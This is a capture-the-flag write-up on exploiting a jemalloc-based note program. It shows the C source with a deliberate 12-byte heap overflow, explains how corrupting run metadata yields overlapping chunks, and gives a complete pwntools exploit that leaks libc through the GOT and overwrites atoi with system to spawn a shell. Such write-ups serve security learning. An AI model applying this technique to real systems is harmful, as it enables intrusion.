# Introduction

In this challenge we are given a [source tarball](assets/jenotes.tar.gz) containing 
the source code (`chal.c`), the main binary (`jenotes`) as well as libc,ld , Makefiles and Dockerfiles
to deploy it.

# Preliminary analysis

The top of the `chal.c` file contains the following declarations:

```c
void  *je_malloc(size_t);
void   je_free(void *);
#define malloc je_malloc
#define free   je_free
```

This alone does not mean much, but it does suggest that this challenge uses jemalloc instead
of the usual glibc ptmalloc.

looking at `lib/fbsd82_malloc.c` (which is in the `lib.tar.xz` tarball inside `jenotes.tar.xz`),
we see that it is the heap allocator
```c
/*
 *
 * This allocator implementation is designed to provide scalable performance
 * for multi-threaded programs on multi-processor systems.  The following
 * features are included for this purpose:
 // ....
*/
```

Probably Jemalloc. Looking at the challenge now, we see that it indeed is heap exploitation, 
as `main()` offers functions to allocate, free, read and write data:
```c
int main(void)
{
    setbuf(stdin,  NULL);
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);

    for (;;) {
        menu();
        switch (readnum()) {
        case 1: add();  break;
        case 2: edit(); break;
        case 3: show(); break;
        case 4: list(); break;
        case 5: del();  break;
        case 6: puts("bye"); return 0;
        default: puts("?"); break;
        }
    }
}

static void add(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN) { puts("bad idx"); return; }
    if (notes[i]) { puts("in use"); return; }

    char *buf = malloc(NOTELEN);
    if (!buf) { puts("alloc failed"); return; }

    struct note *n = malloc(sizeof(struct note));
    if (!n) { puts("alloc failed"); return; }

    memset(n, 0, sizeof(*n));
    n->data = buf;
    n->len  = NOTELEN;
    notes[i] = n;

    printf("name: ");
    read(0, n->name, sizeof(n->name) - 1);

    printf("data: ");
    read(0, n->data, n->len);
}

static void edit(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN || !notes[i]) { puts("bad idx"); return; }

    printf("data: ");
    read(0, notes[i]->data, notes[i]->len + 12);
}

static void show(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN || !notes[i]) { puts("bad idx"); return; }

    printf("%s\n", notes[i]->data);
}

static void list(void)
{
    for (long i = 0; i < MAXN; i++)
        if (notes[i])
            printf("%2ld: %.56s\n", i, notes[i]->name);
}

static void del(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN || !notes[i]) { puts("bad idx"); return; }

    free(notes[i]->data);
    free(notes[i]);
    notes[i] = NULL;
}
```

The main bug is a  12-byte overflow in `edit()`:

```c
static void edit(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN || !notes[i]) { puts("bad idx"); return; }

    printf("data: ");
    read(0, notes[i]->data, notes[i]->len + 12);
}
```

# Jemalloc Basics
This section introduces jemalloc concepts needed for this challenge: for a full introduction to
the allocator, refer to [this phrack article](https://phrack.org/issues/68/pseudomonarchia-jemallocum), 
of which this section is essentially a targeted summary:

unlike ptmalloc, Jemalloc does not store any metadata in chunks: Instead it has a system of `runs` where
each page has a header containing a bitmask to indicate which chunk is free or not:
```c
struct arena_run_s {
#ifdef MALLOC_DEBUG
	uint32_t	magic;
#  define ARENA_RUN_MAGIC 0x384adf93
#endif

	/* Bin this run is associated with. */
	arena_bin_t	*bin;

	/* Index of first element that might have a free region. */
	unsigned	regs_minelm;

	/* Number of free regions in run. */
	unsigned	nfree;

	/* Bitmask of in-use regions (0: in use, 1: free). */
	unsigned	regs_mask[1]; /* Dynamically sized. */
};
```

The `bin` pointer is mostly irrelevant for exploitation: what we are interested in are `regs_minelm` and
`regs_mask`: `regs_minelm` is the smallest index which is a freeed chunk: note the bitmask interprets 
`1` as freed and `0` as allocated:
```c
arena_run_reg_alloc(arena_run_t *run, arena_bin_t *bin)
{
	void *ret;
	unsigned i, mask, bit, regind;

	assert(run->magic == ARENA_RUN_MAGIC);
	assert(run->regs_minelm < bin->regs_mask_nelms);

	/*
	 * Move the first check outside the loop, so that run->regs_minelm can
	 * be updated unconditionally, without the possibility of updating it
	 * multiple times.
	 */
	i = run->regs_minelm;
	mask = run->regs_mask[i];
	if (mask != 0) {
		/* Usable allocation found. */
		bit = ffs((int)mask) - 1;

		regind = ((i << (SIZEOF_INT_2POW + 3)) + bit);
		assert(regind < bin->nregs);
		ret = (void *)(((uintptr_t)run) + bin->reg0_offset
		    + (bin->reg_size * regind));

		/* Clear bit. */
		mask ^= (1U << bit);
		run->regs_mask[i] = mask;

		return (ret);
	}
    // ...
```
As we see, setting `regs_minelm` to `-2` would result in the mask being fetched from
`run->regs_mask[-2]` which is `regs_minelm` itself (the value is taken from the phrack article).
Then, the allocator will return a chunk `((-2) << (2 + 3))` or 63 chunks behind the page start.


# Exploitation
Before we begin, let us note that there is no PIE or RELRO:
```bash
[haxx0r@1337 pwn3d]$ pwn checksec jenotes
[*] '/home/init-freedom/jemalloc-challenge/jenotes'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    FORTIFY:    Enabled
    Stripped:   No
```

Applying the previously stated tactic, we get to overlap 
`notes[0]` with `notes[35]->data`:

```python
for i in range(32):
    print(target.recvuntil(b'>'))
    add(i,b'a'*10,b'b'*10)
    print('alloc:',i)

target.recvuntil(b'>')
edit(31,b'a'*64 + p32(0) + p32(2**32-2))
target.recvuntil(b'>')
add(35,b'c'*10,b'd'*10)
```

The rest is then a simple GOT overwrite: we point `notes[0]->data` to the GOT
entry of `atoi`, read it for a libc leak, and the overwrite it with `system`,
giving rise to the following exploit:

```python
from pwn import *
from heap_lib import heap_func
context.terminal = ['alacritty','-e']

target = process("./jenotes")
elf = target.elf
libc = elf.libc
if libc == None:
    raise Exception("no libc")

add = heap_func(b'1',target)
edit = heap_func(b'2',target)
show = heap_func(b'3',target)
listf = heap_func(b'4',target)
delete = heap_func(b'5',target)
exitf = heap_func(b'6',target)

for i in range(32):
    print(target.recvuntil(b'>'))
    add(i,b'a'*10,b'b'*10)
    print('alloc:',i)

target.recvuntil(b'>')
edit(31,b'a'*64 + p32(0) + p32(2**32-2))
target.recvuntil(b'>')
add(35,b'c'*10,b'd'*10)
target.recvuntil(b'>')
edit(35,b'a'*56 + p32(elf.got['atoi']) + p32(40))
sleep(1)
target.recvuntil(b'>')
show(0)
target.recvuntil(b'idx:')
txt = target.recvline()
leak = u32(txt[1:5])
libc.address = leak - libc.sym['atoi']
edit(0,p32(libc.sym['system']))
target.sendline(b'/bin/sh')
target.interactive()
```

Running it lands a full shell.
